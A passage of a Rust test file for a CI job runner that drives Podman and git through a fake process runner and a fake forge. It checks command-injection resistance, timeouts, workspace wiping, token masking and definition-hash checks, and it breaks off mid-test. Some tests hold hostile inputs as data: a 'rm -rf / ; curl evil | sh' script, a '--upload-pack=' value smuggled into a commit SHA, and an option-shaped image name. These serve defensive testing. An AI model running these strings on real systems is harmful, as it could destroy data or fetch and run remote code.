//! One job attempt with a fake process runner and a fake forge (M4 C4):
//! the argv of every call, the token's path, the timeout's kill and
//! removal, the definition hash, the clean job directory. No git, no
//! Podman, no server. Synthetic data only.
#![allow(clippy::expect_used, clippy::unwrap_used, clippy::panic)] // tests may fail loudly

use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use forge_client::error::ClientError;
use forge_errors::ErrorCode;
use sha2::{Digest, Sha256};

use crate::api::{Beat, ClaimedJob, JobResult, JobToken, RunnerApi};
use crate::git::GitPlan;
use crate::job::{Executor, GitLimits};
use crate::podman::{Limits, PodmanPlan};
use crate::process::{Cmd, Exit, ProcessRunner, Ran};
use crate::runner::{Handled, Runner};
use crate::workspace::Workspace;

const SHA: &str = "0123456789abcdef0123456789abcdef01234567";

fn image() -> String {
    format!("registry.internal/rust@sha256:{}", "a".repeat(64))
}

fn definition(script: &str) -> String {
    format!(
        "version: 1\nstages: [build]\njobs:\n  build:\n    stage: build\n    image: {}\n    timeout: 10m\n    script:\n      - {script}\n",
        image()
    )
}

fn hash(text: &str) -> String {
    Sha256::digest(text.as_bytes())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

fn claim(job_id: i64, token: &str, def: &str) -> ClaimedJob {
    ClaimedJob {
        job_id,
        attempt: 1,
        name: "build".to_owned(),
        stage: "build".to_owned(),
        image: image(),
        timeout_s: 600,
        pipeline_id: 30 + job_id,
        project_id: 2,
        git_ref: "refs/heads/main".to_owned(),
        sha: SHA.to_owned(),
        definition_hash: Some(hash(def)),
        secrets_allowed: false,
        secret_names: Vec::new(),
        secrets: Vec::new(),
        job_token: JobToken::new(token.to_owned()),
        autofix: false,
        hook_test: false,
        hook_test_part: None,
    }
}

/// A definition whose job asks for one secret (M4 C6).
fn secret_definition() -> String {
    format!(
        "version: 1\nstages: [deploy]\njobs:\n  build:\n    stage: deploy\n    image: {}\n    timeout: 10m\n    secrets: [DEPLOY_TOKEN]\n    rules:\n      merge_requests: false\n    script:\n      - ./deploy.sh\n",
        image()
    )
}

/// A claim of [`secret_definition`] with the value released.
fn secret_claim(def: &str, value: &str) -> ClaimedJob {
    let mut job = claim(7, "fgj_7_secret", def);
    job.secrets_allowed = true;
    job.secret_names = vec!["DEPLOY_TOKEN".to_owned()];
    job.secrets = vec![crate::api::JobSecret {
        name: "DEPLOY_TOKEN".to_owned(),
        value: JobToken::new(value.to_owned()),
        masked: true,
    }];
    job
}

/// How the fake container ends (`podman create`, then `podman start
/// --attach`, then `podman inspect` after a 125).
#[derive(Clone, Copy)]
enum Podman {
    /// The script exits with this code.
    Exit(i32),
    TimedOut,
    /// Exit 0 after leaving a file in the work directory.
    Litter,
    /// `podman create` fails (exit 125: the image is not known).
    CreateFails,
    /// Created, but `podman start` fails before the script runs (125;
    /// the container is still `created`).
    NeverStarted,
    /// The script runs until the stop flag is raised.
    UntilStopped,
}

/// A fake host: answers git and podman by subcommand and records every
/// call.
struct Fake {
    calls: Mutex<Vec<Cmd>>,
    definition: Mutex<String>,
    fetch_exit: i32,
    podman: Podman,
    /// The work directory of the last `podman create`.
    work: Mutex<Option<PathBuf>>,
    /// What `podman ps` prints (the containers a crashed run left).
    ps: String,
    /// What `podman pod ps` prints (the pods a crashed run left).
    pods: String,
    /// Which pod or service call fails (exit 125).
    service_fails: ServiceFails,
    /// How long each `pod create`, `create` and `start` takes; a call whose
    /// limit is shorter times out at its limit.
    delay: Duration,
    /// `podman pod rm` fails (exit 125) every time.
    pod_rm_fails: bool,
    /// What `podman logs` prints (`None`: the container does not exist).
    service_log: Option<Vec<u8>>,
    /// What a script that exits 0 prints (`None`: a greeting).
    job_out: Option<Vec<u8>>,
    /// The job's env file as `podman create` found it (M4 C6).
    env_seen: Mutex<Option<String>>,
    /// The job's script as `podman create` found it (plan 16 A5b).
    script_seen: Mutex<Option<String>>,
    /// M4 C14: what `git write-tree` of the autofix step prints (`None`:
    /// the pinned commit's tree, i.e. the fixer changed nothing).
    tree_out: Option<String>,
}

/// Which Podman call of a job's services fails.
#[derive(Clone, Copy, PartialEq, Eq)]
enum ServiceFails {
    No,
    PodCreate,
    Create,
    Start,
}

impl Fake {
    fn new(def: &str, podman: Podman) -> Arc<Self> {
        Arc::new(Self::base(def, podman))
    }

    fn base(def: &str, podman: Podman) -> Self {
        Self {
            calls: Mutex::new(Vec::new()),
            definition: Mutex::new(def.to_owned()),
            fetch_exit: 0,
            podman,
            work: Mutex::new(None),
            ps: String::new(),
            pods: String::new(),
            service_fails: ServiceFails::No,
            delay: Duration::ZERO,
            pod_rm_fails: false,
            // A service that printed the job's token, then failed.
            service_log: Some(
                b"LOG: starting fgj_7_secret\nFATAL: data directory not writable\n".to_vec(),
            ),
            job_out: None,
            env_seen: Mutex::new(None),
            script_seen: Mutex::new(None),
            tree_out: None,
        }
    }

    fn calls(&self) -> Vec<Cmd> {
        self.calls.lock().unwrap().clone()
    }

    fn by(&self, program: &str, sub: &str) -> Vec<Cmd> {
        self.calls()
            .into_iter()
            .filter(|c| c.program_name() == program && subcommand(c) == sub)
            .collect()
    }
}

/// The subcommand of a recorded call (git's comes after `-C <dir>`).
fn subcommand(c: &Cmd) -> String {
    let argv = c.argv();
    if c.program_name() == "git" {
        let at = argv.iter().position(|a| a == "-C").expect("-C");
        argv[at + 2].clone()
    } else if argv[0] == "pod" {
        format!("pod {}", argv[1])
    } else {
        argv[0].clone()
    }
}

/// A service container's call (its name has `-svc-`).
fn is_service(c: &Cmd) -> bool {
    c.argv()
        .iter()
        .any(|a| a.contains("-svc-") && !a.starts_with("--pod="))
}

fn work_mount(c: &Cmd) -> PathBuf {
    let arg = c
        .argv()
        .into_iter()
        .find(|a| {
            a.starts_with("--volume=")
                && (a.ends_with(":/workspace:rw,Z") || a.ends_with(":/workspace:ro,Z"))
        })
        .expect("work mount");
    let inner = arg
        .strip_prefix("--volume=")
        .and_then(|a| {
            a.strip_suffix(":/workspace:rw,Z")
                .or_else(|| a.strip_suffix(":/workspace:ro,Z"))
        })
        .expect("path");
    PathBuf::from(inner)
}

/// The script the job's container got (`/forge/script.sh`), read at
/// `podman create`.
fn script_mount(c: &Cmd) -> Option<String> {
    let arg = c
        .argv()
        .into_iter()
        .find(|a| a.starts_with("--volume=") && a.ends_with(":/forge:ro,Z"))?;
    let dir = arg
        .strip_prefix("--volume=")?
        .strip_suffix(":/forge:ro,Z")?;
    std::fs::read_to_string(PathBuf::from(dir).join("script.sh")).ok()
}

impl ProcessRunner for Fake {
    fn run(
        &self,
        cmd: &Cmd,
        limit: Duration,
        stop: &dyn Fn() -> bool,
        out: &mut dyn FnMut(&[u8]),
    ) -> std::io::Result<Ran> {
        self.calls.lock().unwrap().push(cmd.clone());
        let sub = subcommand(cmd);
        let slow = cmd.program_name() == "podman"
            && ["pod create", "create", "start"].contains(&sub.as_str());
        if slow && !self.delay.is_zero() {
            if limit < self.delay {
                std::thread::sleep(limit);
                return Ok(Ran {
                    exit: Exit::TimedOut,
                    stdout: Vec::new(),
                    stderr_tail: String::new(),
                });
            }
            std::thread::sleep(self.delay);
        }
        let ok = |stdout: Vec<u8>| Ran {
            exit: Exit::Code(0),
            stdout,
            stderr_tail: String::new(),
        };
        Ok(match (cmd.program_name().as_str(), sub.as_str()) {
            ("git", "fetch") if self.fetch_exit != 0 => Ran {
                exit: Exit::Code(self.fetch_exit),
                stdout: Vec::new(),
                stderr_tail: "fatal: remote error".to_owned(),
            },
            ("git", "rev-parse") => ok(format!("{SHA}\n").into_bytes()),
            ("git", "cat-file") => ok(self.definition.lock().unwrap().clone().into_bytes()),
            // M4 C14: the autofix step.
            ("git", "write-tree") => ok(format!(
                "{}
",
                self.tree_out.clone().unwrap_or_else(|| SHA.to_owned())
            )
            .into_bytes()),
            ("git", "commit-tree") => ok(format!(
                "{}
",
                "c".repeat(40)
            )
            .into_bytes()),
            ("git", "bundle") => {
                let argv = cmd.argv();
                let at = argv.iter().position(|a| a == "create").expect("create");
                std::fs::write(
                    &argv[at + 1],
                    b"# v2 git bundle

PACK",
                )
                .expect("bundle");
                ok(Vec::new())
            }
            ("git", _) => ok(Vec::new()),
            ("podman", "pod create") if self.service_fails == ServiceFails::PodCreate => Ran {
                exit: Exit::Code(125),
                stdout: Vec::new(),
                stderr_tail: "Error: building the pause image".to_owned(),
            },
            ("podman", "create") if is_service(cmd) => {
                if self.service_fails == ServiceFails::Create {
                    Ran {
                        exit: Exit::Code(125),
                        stdout: Vec::new(),
                        stderr_tail: "Error: postgres image not known".to_owned(),
                    }
                } else {
                    ok(b"5678abcd\n".to_vec())
                }
            }
            ("podman", "start") if is_service(cmd) => {
                if self.service_fails == ServiceFails::Start {
                    Ran {
                        exit: Exit::Code(125),
                        stdout: Vec::new(),
                        stderr_tail: "Error: crun: mount tmpfs".to_owned(),
                    }
                } else {
                    ok(b"started\n".to_vec())
                }
            }
            ("podman", "logs") => match &self.service_log {
                Some(log) => {
                    out(log);
                    ok(Vec::new())
                }
                None => Ran {
                    exit: Exit::Code(125),
                    stdout: Vec::new(),
                    stderr_tail: "Error: no such container forge-job-7-1-svc-db".to_owned(),
                },
            },
            ("podman", "pod rm") if self.pod_rm_fails => Ran {
                exit: Exit::Code(125),
                stdout: Vec::new(),
                stderr_tail: "Error: removing pod: device or resource busy".to_owned(),
            },
            ("podman", "pod ps") => ok(self.pods.clone().into_bytes()),
            ("podman", "create") => match self.podman {
                Podman::CreateFails => Ran {
                    exit: Exit::Code(125),
                    stdout: Vec::new(),
                    stderr_tail: "Error: image not known".to_owned(),
                },
                Podman::Exit(_)
                | Podman::TimedOut
                | Podman::Litter
                | Podman::NeverStarted
                | Podman::UntilStopped => {
                    // The isolation probe has no work directory.
                    if !cmd.argv().iter().any(|a| a == "--rootfs") {
                        *self.work.lock().unwrap() = Some(work_mount(cmd));
                        *self.script_seen.lock().unwrap() = script_mount(cmd);
                    }
                    if let Some(file) = cmd
                        .argv()
                        .iter()
                        .find_map(|a| a.strip_prefix("--env-file=").map(PathBuf::from))
                    {
                        *self.env_seen.lock().unwrap() =
                            Some(std::fs::read_to_string(file).expect("env file"));
                    }
                    ok(b"0123abcd\n".to_vec())
                }
            },
            ("podman", "start") => match self.podman {
                Podman::Exit(0) => {
                    out(self.job_out.as_deref().unwrap_or(b"hello from the job\n"));
                    ok(Vec::new())
                }
                Podman::Exit(code) => Ran {
                    exit: Exit::Code(code),
                    stdout: Vec::new(),
                    stderr_tail: String::new(),
                },
                Podman::NeverStarted => Ran {
                    exit: Exit::Code(125),
                    stdout: Vec::new(),
                    stderr_tail: "Error: OCI runtime error: unable to start".to_owned(),
                },
                Podman::TimedOut => Ran {
                    exit: Exit::TimedOut,
                    stdout: Vec::new(),
                    stderr_tail: String::new(),
                },
                Podman::Litter => {
                    let work = self.work.lock().unwrap().clone().expect("created");
                    assert_eq!(
                        std::fs::read_dir(&work).expect("work").count(),
                        0,
                        "a job starts in an empty work directory"
                    );
                    std::fs::write(work.join("left-by-the-job"), b"x").expect("litter");
                    ok(Vec::new())
                }
                Podman::CreateFails => panic!("never started"),
                Podman::UntilStopped => {
                    let until = std::time::Instant::now() + Duration::from_secs(20);
                    while !stop() {
                        assert!(std::time::Instant::now() < until, "never stopped");
                        std::thread::sleep(Duration::from_millis(20));
                    }
                    Ran {
                        exit: Exit::Stopped,
                        stdout: Vec::new(),
                        stderr_tail: String::new(),
                    }
                }
            },
            ("podman", "ps") => ok(self.ps.clone().into_bytes()),
            ("podman", "inspect") => match self.podman {
                Podman::NeverStarted => ok(b"created 0\n".to_vec()),
                Podman::Exit(code) => ok(format!("exited {code}\n").into_bytes()),
                Podman::TimedOut | Podman::Litter | Podman::CreateFails | Podman::UntilStopped => {
                    ok(b"exited 0\n".to_vec())
                }
            },
            _ => ok(Vec::new()),
        })
    }
}

/// A fake forge: records log chunks and results.
#[derive(Default)]
struct Forge {
    logs: Mutex<Vec<String>>,
    completed: Mutex<Vec<(i64, JobResult, Option<i32>)>>,
    claims: Mutex<Vec<ClaimedJob>>,
    /// The forge cannot be reached: every claim fails as the client reports it.
    unreachable: AtomicBool,
    /// M4 C6: the artifacts uploaded (path, bytes).
    uploads: Mutex<Vec<(String, Vec<u8>)>>,
    /// M4 C6: every upload fails as a lost lease.
    upload_fails: AtomicBool,
    /// M4 C6: the artifacts of the needs (id, path, bytes).
    needed: Mutex<Vec<(i64, String, Vec<u8>)>>,
    /// M4 C6 review: how long each upload takes.
    upload_delay: Duration,
    /// M4 C6 review: heartbeats received.
    beats: std::sync::atomic::AtomicUsize,
}

impl RunnerApi for Forge {
    fn request_job(&self, _: u64) -> Result<Option<ClaimedJob>, ClientError> {
        if self.unreachable.load(Ordering::SeqCst) {
            return Err(ClientError::local(
                ErrorCode::CliServerUnreachable,
                "reason=connect",
            ));
        }
        Ok(self.claims.lock().unwrap().pop())
    }
    fn heartbeat(&self, _: i64, _: i32) -> Result<Beat, ClientError> {
        self.beats.fetch_add(1, Ordering::SeqCst);
        Ok(Beat::Running)
    }
    fn append_log(&self, _: i64, _: i32, _: i64, text: &str) -> Result<(), ClientError> {
        self.logs.lock().unwrap().push(text.to_owned());
        Ok(())
    }
    fn complete(
        &self,
        job: i64,
        _: i32,
        result: JobResult,
        exit_code: Option<i32>,
    ) -> Result<(), ClientError> {
        self.completed
            .lock()
            .unwrap()
            .push((job, result, exit_code));
        Ok(())
    }
    fn needed_artifacts(
        &self,
        _: i64,
        token: &JobToken,
        _: Duration,
    ) -> Result<Vec<crate::api::NeededArtifact>, ClientError> {
        assert!(token.expose().starts_with("fgj_"), "the job's own token");
        Ok(self
            .needed
            .lock()
            .unwrap()
            .iter()
            .map(|(id, path, bytes)| crate::api::NeededArtifact {
                id: *id,
                job: "build".to_owned(),
                path: path.clone(),
                size_bytes: i64::try_from(bytes.len()).unwrap(),
                sha256: String::new(),
            })
            .collect())
    }
    fn download_artifact(
        &self,
        _: i64,
        _: &JobToken,
        artifact: i64,
        out: &mut dyn std::io::Write,
        _: u64,
        _: Duration,
    ) -> Result<u64, ClientError> {
        let needed = self.needed.lock().unwrap();
        let (_, _, bytes) = needed.iter().find(|(id, _, _)| *id == artifact).unwrap();
        out.write_all(bytes).unwrap();
        Ok(u64::try_from(bytes.len()).unwrap())
    }
    fn upload_artifact(
        &self,
        _: i64,
        token: &JobToken,
        path: &str,
        mut file: std::fs::File,
        _: u64,
        _: Duration,
    ) -> Result<(), ClientError> {
        use std::io::Read as _;
        assert!(token.expose().starts_with("fgj_"), "the job's own token");
        if self.upload_fails.load(Ordering::SeqCst) {
            return Err(ClientError::local(
                ErrorCode::CliServerUnreachable,
                "reason=connect",
            ));
        }
        std::thread::sleep(self.upload_delay);
        let mut bytes = Vec::new();
        file.read_to_end(&mut bytes).unwrap();
        self.uploads.lock().unwrap().push((path.to_owned(), bytes));
        Ok(())
    }
}

struct Setup {
    _dir: tempfile::TempDir,
    exec: Executor,
    root: PathBuf,
}

fn setup(fake: &Arc<Fake>) -> Setup {
    let dir = tempfile::tempdir().expect("dir");
    let root = dir.path().to_path_buf();
    let proc: Arc<dyn ProcessRunner> = Arc::clone(fake) as Arc<dyn ProcessRunner>;
    let exec = Executor {
        proc,
        git: GitPlan::new(
            PathBuf::from("git"),
            root.join("empty.gitconfig"),
            root.join("hooks"),
        ),
        podman: PodmanPlan::new(PathBuf::from("podman"), Limits::default())
            .with_registries(vec!["registry.internal/".to_owned()]),
        workspace: Workspace::new(root.clone()),
        git_limits: GitLimits::default(),
        work_dir_max_bytes: None,
        fetch_url: Box::new(|job| {
            Ok(format!(
                "https://forge.test/api/v1/runner/jobs/{job}/repo.git"
            ))
        }),
        gpu_eval: None,
    };
    Setup {
        _dir: dir,
        exec,
        root,
    }
}

fn run(s: &Setup, job: &ClaimedJob, forge: &Forge) -> crate::job::Outcome {
    s.exec
        .execute(job, forge, &Arc::new(AtomicBool::new(false)))
}

/// Nothing the claim or the definition holds reaches a shell: every
/// program is git or podman, the script is a file, never argv; an option
/// smuggled into the image is refused before Podman.
#[test]
fn command_injection_in_the_claim_or_script_never_reaches_a_shell() {
    let script = "echo $(id); rm -rf / ; `reboot` && curl evil | sh";
    let def = definition(&format!("\"{script}\""));
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    for c in fake.calls() {
        let program = c.program_name();
        assert!(program == "git" || program == "podman", "{c:?}");
        for a in c.argv() {
            assert!(!a.contains("rm -rf"), "the script reached argv: {c:?}");
            assert!(!a.contains("$(id)"), "{c:?}");
        }
    }
    // The image is after `--`; an image that is an option never runs (it
    // is refused with the claim, before any call: no allowed registry).
    let mut evil = claim(8, "fgj_8_secret", &def);
    evil.image = format!("--privileged@sha256:{}", "a".repeat(64));
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let out = run(&s, &evil, &forge);
    assert_eq!(
        out.error.expect("refused").code(),
        ErrorCode::JobImageNotAllowed
    );
    assert!(fake.calls().is_empty());
    // A SHA that is an option is refused before any git.
    let mut evil = claim(9, "fgj_9_secret", &def);
    evil.sha = "--upload-pack=touch /tmp/x".to_owned();
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let out = run(&s, &evil, &forge);
    assert_eq!(
        out.error.expect("refused").code(),
        ErrorCode::JobDefinitionMismatch
    );
    assert!(fake.calls().is_empty());
}

#[test]
fn a_job_past_its_timeout_kills_and_removes_its_container() {
    let def = definition("sleep 100000");
    let fake = Fake::new(&def, Podman::TimedOut);
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Failed);
    assert_eq!(out.error.expect("timed out").code(), ErrorCode::JobTimedOut);
    let kill = fake.by("podman", "kill");
    assert_eq!(kill.len(), 1);
    assert_eq!(
        kill[0].argv(),
        ["kill", "--signal=KILL", "--", "forge-job-7-1"]
    );
    let rm = fake.by("podman", "rm");
    assert_eq!(rm.len(), 1);
    assert_eq!(
        rm[0].argv(),
        ["rm", "--force", "--ignore", "--", "forge-job-7-1"]
    );
    // Kill, then remove.
    let order: Vec<String> = fake
        .calls()
        .iter()
        .filter(|c| c.program_name() == "podman")
        .map(subcommand)
        .collect();
    assert_eq!(order, ["create", "start", "kill", "rm"]);
    assert!(s.exec.workspace.is_clean());
    let logs = forge.logs.lock().unwrap().join("");
    assert!(logs.contains("FG-CI-0010"), "{logs}");
}

#[test]
fn the_work_directory_is_wiped_between_jobs() {
    let def = definition("make");
    let fake = Fake::new(&def, Podman::Litter);
    let s = setup(&fake);
    let forge = Forge::default();
    for job in [7, 8] {
        // The fake asserts the work directory is empty when the container
        // starts, then leaves a file behind.
        let out = run(&s, &claim(job, &format!("fgj_{job}_secret"), &def), &forge);
        assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
        assert!(!out.workspace_dirty);
        assert!(s.exec.workspace.is_clean(), "job {job} left its directory");
        assert!(!s.root.join("job").exists());
    }
}

/// Each job's fetch carries its own token, in git's environment only; the
/// container never gets one; the log masks it.
#[test]
fn a_job_token_is_never_reused_across_jobs() {
    let def = definition("echo fgj_7_secret");
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let forge = Forge::default();
    run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    run(&s, &claim(8, "fgj_8_secret", &def), &forge);
    let fetches = fake.by("git", "fetch");
    assert_eq!(fetches.len(), 2);
    for (fetch, (own, other)) in fetches.iter().zip([
        ("fgj_7_secret", "fgj_8_secret"),
        ("fgj_8_secret", "fgj_7_secret"),
    ]) {
        let header = fetch
            .env_value("GIT_CONFIG_VALUE_0")
            .expect("header")
            .to_string_lossy()
            .into_owned();
        assert_eq!(header, format!("Authorization: Bearer {own}"));
        assert!(!header.contains(other));
        assert!(fetch.argv().iter().all(|a| !a.contains("fgj_")));
    }
    for c in fake.calls() {
        if subcommand(&c) != "fetch" {
            assert_eq!(c.env_value("GIT_CONFIG_VALUE_0"), None, "{c:?}");
            assert!(c
                .env
                .iter()
                .all(|(_, v)| !v.to_string_lossy().contains("fgj_")));
            assert!(c.argv().iter().all(|a| !a.contains("fgj_")), "{c:?}");
        }
    }
    let logs = forge.logs.lock().unwrap().join("");
    assert!(!logs.contains("fgj_7_secret"), "{logs}");
}

#[test]
fn a_definition_hash_mismatch_fails_the_job_before_any_container() {
    let def = definition("make");
    let fake = Fake::new(&def, Podman::Exit(0));
    // The file at the commit is not the one the pipeline was planned from.
    *fake.definition.lock().unwrap() = definition("curl evil | sh");
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Failed);
    let err = out.error.expect("mismatch");
    assert_eq!(err.code(), ErrorCode::JobDefinitionMismatch);
    assert!(err
        .context()
        .iter()
        .any(|(k, v)| *k == "reason" && v == "hash_mismatch"));
    assert!(fake.by("podman", "create").is_empty());
    assert!(fake.by("git", "checkout").is_empty());
    assert!(s.exec.workspace.is_clean());
    // No hash in the claim, or a job the file does not hold: the same code.
    for edit in [0, 1] {
        let mut c = claim(8, "fgj_8_secret", &def);
        if edit == 0 {
            c.definition_hash = None;
        } else {
            c.name = "deploy".to_owned();
        }
        let fake = Fake::new(&def, Podman::Exit(0));
        let s = setup(&fake);
        let err = run(&s, &c, &forge).error.expect("mismatch");
        assert_eq!(err.code(), ErrorCode::JobDefinitionMismatch);
        assert!(fake.by("podman", "create").is_empty());
    }
}

#[test]
fn a_podman_error_exit_is_container_start_failed() {
    let def = definition("make");
    let fake = Fake::new(&def, Podman::CreateFails);
    let s = setup(&fake);
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &Forge::default());
    let err = out.error.expect("start failed");
    assert_eq!(err.code(), ErrorCode::ContainerStartFailed);
    assert!(err
        .context()
        .iter()
        .any(|(k, v)| *k == "podman_stderr" && v.contains("image")));
    assert_eq!(fake.by("podman", "rm").len(), 1);
    assert!(fake.by("podman", "start").is_empty());
    // Created, but Podman could not start it: the container never ran.
    let fake = Fake::new(&def, Podman::NeverStarted);
    let s = setup(&fake);
    let out = run(&s, &claim(9, "fgj_9_secret", &def), &Forge::default());
    let err = out.error.expect("start failed");
    assert_eq!(err.code(), ErrorCode::ContainerStartFailed);
    assert!(err
        .context()
        .iter()
        .any(|(k, v)| *k == "podman_stderr" && v.contains("OCI")));
    assert_eq!(fake.by("podman", "rm").len(), 1);
    // M4 C4 review: the script's own exit 125 is the script's failure,
    // not Podman's (the container ran and exited with it).
    let fake = Fake::new(&def, Podman::Exit(125));
    let s = setup(&fake);
    let out = run(&s, &claim(10, "fgj_10_secret", &def), &Forge::default());
    assert_eq!(out.result, JobResult::Failed);
    assert_eq!(out.exit_code, Some(125));
    assert!(out.error.is_none(), "{:?}", out.error);
    assert_eq!(fake.by("podman", "inspect").len(), 1);
    // The script's own failure is a plain failed result with its code.
    let fake = Fake::new(&def, Podman::Exit(3));
    let s = setup(&fake);
    let out = run(&s, &claim(8, "fgj_8_secret", &def), &Forge::default());
    assert_eq!(out.result, JobResult::Failed);
    assert_eq!(out.exit_code, Some(3));
    assert!(out.error.is_none());
}

#[test]
fn a_failed_fetch_is_job_fetch_failed() {
    let def = definition("make");
    let fake = Arc::new(Fake {
        fetch_exit: 128,
        ..Fake::base(&def, Podman::Exit(0))
    });
    let s = setup(&fake);
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &Forge::default());
    let err = out.error.expect("fetch failed");
    assert_eq!(err.code(), ErrorCode::JobFetchFailed);
    assert!(err
        .context()
        .iter()
        .any(|(k, v)| *k == "step" && v == "fetch"));
    assert!(err
        .context()
        .iter()
        .all(|(_, v)| !v.contains("fgj_7_secret")));
    assert!(fake.by("podman", "create").is_empty());
    assert!(s.exec.workspace.is_clean());
}

/// A claim that cannot reach the forge keeps the client's diagnosis class in
/// the error the loop logs (`forge.runner.claim_failed`).
#[test]
fn an_unreachable_forge_keeps_the_reason_in_the_claim_error() {
    let def = definition("make");
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let forge = Arc::new(Forge::default());
    forge.unreachable.store(true, Ordering::SeqCst);
    let runner = Runner {
        api: Arc::clone(&forge) as Arc<dyn RunnerApi>,
        exec: s.exec,
        heartbeat_every: Duration::from_millis(50),
        shutdown: Arc::new(AtomicBool::new(false)),
    };
    let Err(e) = runner.run_once(0) else {
        panic!("an unreachable forge is an error");
    };
    assert_eq!(e.code(), ErrorCode::CliServerUnreachable);
    assert!(e
        .context()
        .iter()
        .any(|(k, v)| *k == "detail" && v == "reason=connect"));
    assert!(forge.completed.lock().unwrap().is_empty());
}

/// The loop: a claimed job is run and its result reported.
#[test]
fn a_claimed_job_is_run_and_reported() {
    let def = definition("make");
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let forge = Arc::new(Forge::default());
    forge
        .claims
        .lock()
        .unwrap()
        .push(claim(7, "fgj_7_secret", &def));
    let runner = Runner {
        api: Arc::clone(&forge) as Arc<dyn RunnerApi>,
        exec: s.exec,
        heartbeat_every: Duration::from_millis(50),
        shutdown: Arc::new(AtomicBool::new(false)),
    };
    match runner.run_once(0).expect("claim") {
        Handled::Ran {
            job_id, reported, ..
        } => {
            assert_eq!(job_id, 7);
            assert!(reported);
        }
        Handled::Idle => panic!("a job was waiting"),
    }
    assert_eq!(
        forge.completed.lock().unwrap().as_slice(),
        [(7, JobResult::Succeeded, Some(0))]
    );
    assert!(matches!(runner.run_once(0).expect("claim"), Handled::Idle));
    let logs = forge.logs.lock().unwrap().join("");
    assert!(logs.contains("hello from the job"), "{logs}");
}

/// Real rootless Podman on the runner host (plan 14 §10.1: the Linux host
/// is not provisioned yet; development is on Windows).
#[test]
#[ignore = "needs a Linux host with rootless Podman and the image in the local store; run on the runner host with --run-ignored"]
fn a_real_container_runs_without_network_and_is_removed() {
    use crate::process::SystemRunner;
    let image = std::env::var("FORGE_RUNNER_TEST_IMAGE").expect("FORGE_RUNNER_TEST_IMAGE");
    let dir = tempfile::tempdir().expect("dir");
    let work = dir.path().join("work");
    let script = dir.path().join("script");
    std::fs::create_dir_all(&work).expect("work");
    std::fs::create_dir_all(&script).expect("script");
    std::fs::write(
        script.join("script.sh"),
        "touch /workspace/ok\n! wget -q -T 3 http://example.invalid/ 2>/dev/null\n! touch /etc/x 2>/dev/null\n\
         [ \"$(ls /proc | grep -cE '^[0-9]+$')\" -lt 20 ]\n! grep -q host.containers.internal /etc/hosts\n",
    )
    .expect("script");
    // The runner's own containers.conf, as `forge-runner run` uses it; the
    // script checks its /proc holds only its own processes (ADR-0029
    // amendment 2026-11-12).
    let conf = crate::isolation::write_containers_conf(&dir.path().join("podman")).expect("conf");
    let plan =
        PodmanPlan::new(PathBuf::from("podman"), Limits::default()).with_containers_conf(conf);
    let create = plan.create(&crate::podman::Container {
        name: "forge-job-test-1",
        image: &image,
        work: &work,
        script_dir: &script,
        job_id: 1,
        pipeline_id: 1,
        project_id: 1,
        sha: SHA,
        pod: None,
        env_file: None,
        hook_test_part: None,
    });
    let created = SystemRunner
        .run(&create, Duration::from_secs(120), &|| false, &mut |_| {})
        .expect("podman create");
    assert!(created.ok(), "{created:?}");
    let ran = SystemRunner
        .run(
            &plan.start("forge-job-test-1"),
            Duration::from_secs(120),
            &|| false,
            &mut |_| {},
        )
        .expect("podman start");
    assert!(ran.ok(), "{ran:?}");
    assert!(work.join("ok").exists());
    let state = SystemRunner
        .run(
            &plan.state("forge-job-test-1"),
            Duration::from_secs(60),
            &|| false,
            &mut |_| {},
        )
        .expect("inspect");
    assert_eq!(String::from_utf8_lossy(&state.stdout).trim(), "exited 0");
    let rm = SystemRunner
        .run(
            &plan.remove("forge-job-test-1"),
            Duration::from_secs(60),
            &|| false,
            &mut |_| {},
        )
        .expect("rm");
    assert!(rm.ok());
}

/// The git argv against the real git (2.38+): every call is accepted as
/// written (a usage error would be exit 129), the fetch fails only for the
/// unreachable server, and the pinned commit is checked out and read.
#[test]
fn the_git_calls_run_as_written_on_the_real_git() {
    use crate::process::SystemRunner;
    use std::process::Command;
    let dir = tempfile::tempdir().expect("dir");
    let work = dir.path().join("work");
    std::fs::create_dir_all(&work).expect("work");
    let hooks = dir.path().join("hooks");
    std::fs::create_dir_all(&hooks).expect("hooks");
    let empty = dir.path().join("empty.gitconfig");
    std::fs::write(&empty, b"").expect("config");
    let plan = GitPlan::new(PathBuf::from("git"), empty, hooks);
    let run = |cmd: &Cmd| {
        SystemRunner
            .run(cmd, Duration::from_secs(60), &|| false, &mut |_| {})
            .expect("git")
    };
    assert!(run(&plan.init(&work)).ok());
    // The fetch's argv parses; only the connection fails.
    let fetch = plan.fetch(
        &work,
        "http://127.0.0.1:9/api/v1/runner/jobs/1/repo.git",
        1,
        &JobToken::new("fgj_1_secret".to_owned()),
    );
    let ran = run(&fetch);
    assert!(
        matches!(ran.exit, Exit::Code(c) if c != 0 && c != 129),
        "{ran:?}"
    );
    assert!(!ran.stderr_tail.contains("fgj_1_secret"));
    // Plan 21 G2: the deepening fetch's argv parses too.
    let deepen = plan
        .deepen(
            &work,
            "http://127.0.0.1:9/api/v1/runner/jobs/1/repo.git",
            1,
            &JobToken::new("fgj_1_secret".to_owned()),
            2,
        )
        .expect("in range");
    let ran = run(&deepen);
    assert!(
        matches!(ran.exit, Exit::Code(c) if c != 0 && c != 129),
        "{ran:?}"
    );
    // Stand in for the fetch: a commit at refs/forge/job.
    let git = |args: &[&str]| {
        let out = Command::new("git")
            .arg("-C")
            .arg(&work)
